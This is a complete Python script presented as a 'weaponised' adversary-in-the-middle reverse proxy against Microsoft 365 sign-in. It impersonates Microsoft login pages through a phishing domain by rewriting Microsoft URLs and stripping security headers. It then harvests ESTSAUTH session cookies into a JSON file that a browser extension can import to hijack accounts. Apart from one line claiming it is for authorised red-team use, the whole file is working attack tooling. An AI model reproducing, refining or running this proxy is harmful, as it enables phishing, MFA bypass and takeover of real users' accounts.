#!/usr/bin/env python3
"""
offensive_aitm_proxy_static.py – Weaponised AiTM reverse proxy for Microsoft 365.
Static domain (edit the variables below).
Captures ESTSAUTHPERSISTENT cookies and saves as EditThisCookie JSON.
For authorised red‑team testing ONLY.
"""

import http.server
import socketserver
import ssl
import urllib.request
import urllib.parse
import re
import sys
import os
import json
import datetime

# ========== CONFIGURATION (EDIT THESE) ==========
PHISH_DOMAIN = "your-domain.trycloudflare.com"   # e.g., from cloudflared tunnel
TARGET_HOST  = "login.microsoftonline.com"
LISTEN_PORT  = 8443
COOKIE_FILE  = "captured_cookies.json"
# ===============================================

# ---------- URL‑rewriting rules ----------
def build_rewrite_rules(phish_domain):
    rules = [
        (re.compile(rb'https?://login\.microsoftonline\.com', re.IGNORECASE),
         f'https://{phish_domain}'.encode()),
        (re.compile(rb'https?://login\.live\.com', re.IGNORECASE),
         f'https://{phish_domain}'.encode()),
        (re.compile(rb'https?://aadcdn\.msftauth\.net', re.IGNORECASE),
         f'https://{phish_domain}'.encode()),
        (re.compile(rb'https?://aadcdn\.msauth\.net', re.IGNORECASE),
         f'https://{phish_domain}'.encode()),
        (re.compile(rb'https?://aadcdn\.msauthimages\.net', re.IGNORECASE),
         f'https://{phish_domain}'.encode()),
        (re.compile(rb'https?://secure\.aadcdn\.microsoftonline-p\.com', re.IGNORECASE),
         f'https://{phish_domain}'.encode()),
        (re.compile(rb'https?://account\.activedirectory\.windowsazure\.com', re.IGNORECASE),
         f'https://{phish_domain}'.encode()),
        (re.compile(rb'https?://graph\.microsoft\.com', re.IGNORECASE),
         f'https://{phish_domain}'.encode()),
        (re.compile(rb'https?://login\.windows\.net', re.IGNORECASE),
         f'https://{phish_domain}'.encode()),
        (re.compile(rb'https?://msauth\.net', re.IGNORECASE),
         f'https://{phish_domain}'.encode()),
        (re.compile(rb'https?://microsoftonline\.com', re.IGNORECASE),
         f'https://{phish_domain}'.encode()),
    ]
    return rules

SESSION_COOKIES = [b"ESTSAUTHPERSISTENT", b"ESTSAUTH", b"ESTSAUTHLIGHT"]

# ---------- Proxy handler ----------
class OffensiveProxyHandler(http.server.BaseHTTPRequestHandler):
    rewrite_rules = build_rewrite_rules(PHISH_DOMAIN)

    def do_GET(self):
        # Ignore favicon – prevents unnecessary disconnect errors
        if self.path == '/favicon.ico':
            self.send_response(404)
            self.end_headers()
            return
        self.proxy_request("GET")

    def do_POST(self):
        self.proxy_request("POST")

    def proxy_request(self, method):
        now = datetime.datetime.now().strftime('%H:%M:%S')
        print(f"[{now}] {method} {self.path}")

        target_url = f"https://{TARGET_HOST}{self.path}"
        body = None
        if self.headers.get('Content-Length'):
            body = self.rfile.read(int(self.headers['Content-Length']))

        req = urllib.request.Request(target_url, data=body, method=method)
        for header, value in self.headers.items():
            if header.lower() in ('host', 'content-length'):
                continue
            req.add_header(header, value)
        req.add_header('Host', TARGET_HOST)

        try:
            resp = urllib.request.urlopen(req, timeout=30)
            resp_body = resp.read()
            resp_headers = dict(resp.getheaders())
            status = resp.getcode()
        except urllib.error.HTTPError as e:
            resp_body = e.read()
            resp_headers = dict(e.headers)
            status = e.code
        except Exception as e:
            print(f"[-] Request to Microsoft failed: {e}")
            self.send_response(502)
            self.end_headers()
            return

        # URL rewriting in body
        for pattern, replacement in self.rewrite_rules:
            resp_body = pattern.sub(replacement, resp_body)

        # Process headers: rewrite Location, capture cookies, strip CSP/Frame-Options
        new_headers = {}
        for key, value in resp_headers.items():
            if key.lower() == 'location':
                for pattern, replacement in self.rewrite_rules:
                    value = pattern.sub(replacement.decode(), value.encode()).decode()
            if key.lower() == 'set-cookie':
                new_cookies = []
                for cookie in value.split(','):
                    cookie = cookie.strip()
                    new_cookies.append(cookie)
                    for cname in SESSION_COOKIES:
                        if cookie.encode().startswith(cname + b"=") or cookie.startswith(cname.decode() + "="):
                            self.capture_cookie(cookie, cname)
                value = ','.join(new_cookies)
            if key.lower() in ('content-security-policy', 'x-frame-options'):
                continue
            new_headers[key] = value

        self.send_response(status)
        for key, value in new_headers.items():
            self.send_header(key, value)
        self.end_headers()

        try:
            self.wfile.write(resp_body)
        except (ConnectionAbortedError, BrokenPipeError, OSError):
            # Client disconnected – normal, ignore
            pass

    def capture_cookie(self, cookie_string, cookie_name):
        parts = cookie_string.split(';')
        name_value = parts[0].split('=', 1)
        if len(name_value) != 2:
            return
        name, value = name_value[0], name_value[1]

        cookie_obj = {
            "domain": ".login.microsoftonline.com",
            "name": name,
            "value": value,
            "path": "/",
            "secure": True,
            "httpOnly": True,
            "expirationDate": int(datetime.datetime.now().timestamp()) + 3600
        }

        captured = []
        if os.path.exists(COOKIE_FILE):
            with open(COOKIE_FILE, "r") as f:
                try:
                    captured = json.load(f)
                except:
                    captured = []
        captured.append(cookie_obj)
        with open(COOKIE_FILE, "w") as f:
            json.dump(captured, f, indent=2)

        print(f"[*] Captured {name} cookie – saved to {COOKIE_FILE}")

    def log_message(self, format, *args):
        pass

# ---------- Main ----------
if __name__ == "__main__":
    print(f"[*] Offensive AiTM proxy starting on port {LISTEN_PORT}")
    print(f"    Target domain: {PHISH_DOMAIN} -> {TARGET_HOST}")
    print(f"    Cookies will be saved to {COOKIE_FILE}")

    httpd = socketserver.ThreadingTCPServer(('', LISTEN_PORT), OffensiveProxyHandler)

    try:
        httpd.serve_forever()
    except KeyboardInterrupt:
        print("\n[*] Shutting down.")